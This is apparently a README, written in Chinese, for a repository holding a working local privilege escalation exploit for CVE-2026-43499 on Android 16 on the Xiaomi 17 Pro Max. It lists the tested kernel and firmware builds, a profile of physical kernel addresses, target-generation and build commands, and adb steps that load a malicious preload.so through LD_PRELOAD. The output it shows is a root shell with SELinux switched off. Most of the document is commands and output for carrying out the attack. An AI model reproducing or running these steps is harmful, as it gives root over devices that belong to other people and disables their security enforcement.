# CVE-2026-43499 for `popsicle`

该仓库包含 CVE-2026-43499 在 Xiaomi 17 Pro Max（`popsicle`）上的 Android 16 本地提权实现。已验证内核：

```text
6.12.23-android16-5-g75e9b1c7ae7c-abogki463945075-4k
```

已测试固件：

```text
OS3.0.313.0.WPBCNXM
OS3.0.315.0.WPBCNXM
```

## Profile

Profile 只包含两个需要从同固件 Root 设备确认的物理地址：

```json
{
  "p0_phys_offset": "0x80000000",
  "p0_kernel_phys_load": "0xc7800000"
}
```

连接已 Root 的设备后可直接检测：

```sh
python3 detect_offset.py
```

## 生成 target

依赖 Python 3 和 `llvm-objdump`：

```sh
python3 generate_target.py \
  --boot boot.img \
  --profile profile_机型.json \
  -o source/src/target.h
```

## 编译

```sh
make -C source clean preload
```

NDK 无法自动发现时：

```sh
NDK_ROOT=/path/to/android-ndk make -C source clean preload
```

最终产物：

```text
source/build/bin/preload.so
```

## 运行

```sh
adb push source/build/bin/preload.so /data/local/tmp/preload.so
adb shell 'chmod 0644 /data/local/tmp/preload.so'
adb shell 'LD_PRELOAD=/data/local/tmp/preload.so /system/bin/true'
adb shell '/data/local/tmp/su -c id'
```

成功时可见：

```text
uid=0(root) gid=0(root) groups=0(root) context=u:r:kernel:s0
direct-root-summary root=1 id=1 su=1/... selinux=1->0 uid=0 euid=0 gid=0 egid=0
```

利用完成后能够点亮、解锁并进入桌面，但新启动的 Android App 无法完成 Framework 初始化造成闪退；重启后 App 启动恢复正常。
